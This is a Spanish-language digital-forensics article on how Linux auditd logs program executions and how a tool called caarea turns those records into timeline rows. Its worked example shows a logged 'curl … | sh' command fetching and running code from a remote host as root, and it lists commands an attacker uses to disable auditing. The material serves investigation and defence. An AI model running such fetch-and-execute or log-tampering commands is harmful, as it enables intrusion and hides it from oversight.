---
layout: post
title: "auditd: cada execve con sus argumentos"
date: 2026-12-20 10:00:00 +0100
category: artifacts
section: execution
order: 300
lang: es
ref: linux-auditd-execve
tags: [linux, auditd, ejecucion, artefactos]
description: "Cómo registra el log de auditoría de Linux las ejecuciones de programas: los registros SYSCALL, EXECVE, CWD y PROCTITLE de un evento, auid frente a uid, argumentos en hexadecimal, la regla que tiene que existir y cómo lo lee caarea."
comments: true
---

El subsistema de auditoría de Linux escribe un registro cuando un proceso hace una llamada al sistema que una regla pide anotar. Con una regla sobre `execve`, cada arranque de programa queda anotado con su lista completa de argumentos. Responde a una pregunta: **qué programa se ejecutó, con qué argumentos, lanzado por qué usuario de login y en qué milisegundo**. Ninguna otra fuente estándar de Linux da las cuatro cosas.

## Dónde está

| Qué | Ruta |
|-----|------|
| Log | `/var/log/audit/audit.log`, rotado como `audit.log.1`, `audit.log.2`... |
| Reglas | `/etc/audit/rules.d/*.rules`, compiladas en `/etc/audit/audit.rules` |
| Configuración del demonio | `/etc/audit/auditd.conf` |

El demonio `auditd` tiene que estar instalado y en marcha. En RHEL y sus derivadas forma parte de la instalación por defecto. En Debian y Ubuntu es el paquete `auditd`, que no viene instalado.

Que el demonio esté en marcha no basta. Las ejecuciones solo se anotan si una regla lo pide:

```
-a always,exit -F arch=b64 -S execve -k exec
-a always,exit -F arch=b32 -S execve -k exec
```

Sin estas reglas el log tiene logins, comandos de `sudo` y arranques de servicios, pero ningún registro `EXECVE`. Comprueba primero las reglas (`auditctl -l` en un equipo encendido, los ficheros de reglas en una imagen).

## Qué registra

Una ejecución es un evento formado por varios registros. Todos los registros del evento comparten el identificador `msg=audit(1796247851.412:8841)`: segundos epoch, milisegundos y un número de serie.

| Registro | Campos que importan |
|----------|---------------------|
| `SYSCALL` | `syscall` (59 es `execve` en x86_64), `success`, `pid`, `ppid`, `auid`, `uid`, `euid`, `tty`, `ses`, `comm`, `exe`, `key` |
| `EXECVE` | `argc` y los argumentos `a0`, `a1`, `a2`... |
| `CWD` | `cwd`: el directorio de trabajo |
| `PATH` | Uno por fichero implicado: el programa, el intérprete |
| `PROCTITLE` | `proctitle`: la línea de comandos en hexadecimal, con los argumentos separados por un byte cero y cortada a 128 bytes |

Tres detalles cambian la lectura:

- **`auid` frente a `uid`.** `auid` es el uid de login. Se fija cuando el usuario inicia sesión y lo heredan todos los procesos de esa sesión. `sudo` y `su` no lo cambian. `uid` y `euid` son la identidad con la que se ejecuta el proceso. `auid=1001 uid=0` significa: el usuario 1001 inició sesión y ahora ejecuta esto como root. `auid=4294967295` significa que no hay sesión de login: un demonio, una tarea de cron, un servicio.
- **Argumentos en hexadecimal.** Un argumento se escribe entre comillas cuando es texto simple (`a1="-c"`). Cuando contiene un espacio o un carácter especial se escribe en hexadecimal y sin comillas (`a2=6375726C...`). Un argumento muy largo se parte en `a2[0]`, `a2[1]`...
- **La hora es un epoch.** No depende de la zona horaria del equipo. Convertida, es UTC.

Dos variantes del formato:

- Una línea puede empezar por `node=<equipo> ` antes de `type=`. Ocurre cuando `name_format` está definido en `auditd.conf` o cuando el log viene de un recolector central.
- Con `log_format = ENRICHED` cada registro termina con los nombres resueltos en mayúsculas: `AUID="alice" UID="root" SYSCALL=execve`.

`sudo` escribe un registro más, `USER_CMD`, con el directorio de trabajo y el comando que se le pidió ejecutar. Existe aunque no haya ninguna regla sobre `execve`.

## Qué se puede afirmar y qué no

Se puede afirmar:

- Que el programa de `exe` arrancó a esa hora con esos argumentos, en ese proceso (`pid`), hijo de `ppid`.
- Qué sesión de login hay detrás (`auid`, `ses`), también después de `sudo` o `su`.
- Que un intento falló: `success=no`.

No se puede afirmar:

- Nada sobre los periodos sin la regla o con el demonio parado.
- Qué hizo el programa después. Eso requiere otras reglas (ficheros, red).
- Qué hizo un script dentro de su intérprete. `python3 x.py` es un `execve`; lo que calcula el script no se anota.

La retención se define en `auditd.conf`: `max_log_file` (tamaño de cada fichero) y `num_logs` (cuántos ficheros se conservan). Con reglas sobre `execve`, un servidor con mucha actividad puede llenarlos en horas o días.

Qué hace un atacante con root: `auditctl -e 0` desactiva la auditoría, `auditctl -D` borra las reglas, `systemctl stop auditd` para el demonio, o edita o borra el fichero de log. Una configuración con `-e 2` bloquea las reglas hasta el siguiente reinicio.

## Un ejemplo resuelto

Dos eventos de `/var/log/audit/audit.log` en `web01`:

```
type=USER_CMD msg=audit(1796247790.118:8830): pid=2099 uid=1001 auid=1001 ses=14 msg='cwd="/home/alice" cmd=2F7573722F62696E2F746565202F6574632F63726F6E2E642F6261636B7570 exe="/usr/bin/sudo" terminal=pts/0 res=success'
type=SYSCALL msg=audit(1796247851.412:8841): arch=c000003e syscall=59 success=yes exit=0 a0=55d0c8a3f2e0 a1=55d0c8a41b10 a2=55d0c8a3d9a0 a3=8 items=2 ppid=2101 pid=2188 auid=1001 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=pts0 ses=14 comm="bash" exe="/usr/bin/bash" key="exec"
type=EXECVE msg=audit(1796247851.412:8841): argc=3 a0="bash" a1="-c" a2=6375726C202D7320687474703A2F2F3139382E35312E3130302E372F78207C207368
type=CWD msg=audit(1796247851.412:8841): cwd="/root"
type=PROCTITLE msg=audit(1796247851.412:8841): proctitle=62617368002D63006375726C202D7320687474703A2F2F3139382E35312E3130302E372F78207C207368
```

Las filas que escribe caarea:

```csv
"2026-12-02T21:43:10.118000Z","web01","linux:audit:user_cmd",0,"live","1001","","/usr/bin/tee","sudo/pam","1001","",2099,"/usr/bin/tee /etc/cron.d/backup (CWD: /home/alice)","var/log/audit/audit.log",,,,,
"2026-12-02T21:44:11.412000Z","web01","linux:audit:execve",0,"live","1001","","/usr/bin/bash","PID: 2101","1001","",2188,"bash -c curl -s http://198.51.100.7/x | sh (CWD: /root)","var/log/audit/audit.log",,,,,
```

Cómo leerlas:

- Los cuatro registros con el número de serie `8841` se han convertido en una fila. La hora es `1796247851.412` en UTC.
- `a2` estaba en hexadecimal porque tiene espacios. Decodificado es `curl -s http://198.51.100.7/x | sh`. La fila une los argumentos con espacios, así que los límites entre argumentos solo están en el registro original.
- Las dos columnas de usuario dicen `1001`: caarea escribe el usuario de login (`auid`). El registro dice `uid=0`, así que esto se ejecutó como root. La fila no lleva el `uid`; hay que leerlo en el log.
- `processname` es `exe`, la ruta real del binario. `parentprocessname` es el PID del padre. Si la fila de ese PID está en la línea de tiempo, caarea le añade el nombre.
- La fila `user_cmd` es lo que se le pidió ejecutar a `sudo`, con el comando decodificado desde hexadecimal.

## Cómo lo lee caarea

caarea lee `audit.log` y sus copias rotadas (`audit.log.1`, también comprimidas con gzip, xz o bzip2), con o sin el prefijo `node=`. Agrupa `SYSCALL`, `EXECVE`, `CWD` y `PROCTITLE` por identificador de evento y escribe una fila por cada llamada `execve` o `execveat`. La línea de comandos son los argumentos de `EXECVE`; si el evento no los tiene, el `PROCTITLE` decodificado; si no tiene ninguno de los dos, `exe`. Una llamada fallida termina en `(FAILED)`.

El usuario es el nombre de `AUID=` cuando el log está enriquecido y, si no, el número de `auid`. Cuando `auid` no está fijado, es `UID=` o `uid`.

| `artifact` | Registro de origen |
|------------|--------------------|
| `linux:audit:execve` | `SYSCALL` + `EXECVE` + `CWD` + `PROCTITLE` |
| `linux:audit:user_cmd` | `USER_CMD` (sudo) |
| `linux:audit:service_start`, `linux:audit:service_stop` | `SERVICE_START`, `SERVICE_STOP` (unidades de systemd) |
| `linux:audit:session_start`, `linux:audit:session_end` | `USER_START`, `USER_END` |
| `linux:audit:abend` | `ANOM_ABEND` (proceso terminado por una señal) |
| `linux:audit:avc_denied` | `AVC` (SELinux denegó una ejecución) |

Cuando `auditd` no está en marcha y el journal de systemd recibió los registros de auditoría, caarea los lee del journal y escribe las mismas filas.

```bash
caarea -d <carpeta> -o timeline.csv
```

El resto de fuentes y opciones está en [caarea: qué se ejecutó en esa máquina](/es/tools/caarea-execution/).

## Referencia rápida

| | |
|---|---|
| **Ubicación** | `/var/log/audit/audit.log*` |
| **Requiere** | `auditd` en marcha y la regla `-a always,exit -F arch=b64 -S execve` |
| **Responde a** | Programa, argumentos, PID, PID del padre, usuario de login, directorio de trabajo |
| **Hora** | Epoch con milisegundos; UTC |
| **Id. de evento** | `msg=audit(<epoch>.<ms>:<serie>)`, común a todos los registros de un evento |
| **`auid`** | Usuario de login, no cambia con `sudo` ni `su`; `4294967295` = sin sesión de login |
| **Retención** | `max_log_file` × `num_logs` en `auditd.conf` |
| **`artifact` en caarea** | `linux:audit:execve`, `linux:audit:user_cmd` y los demás de la tabla anterior |
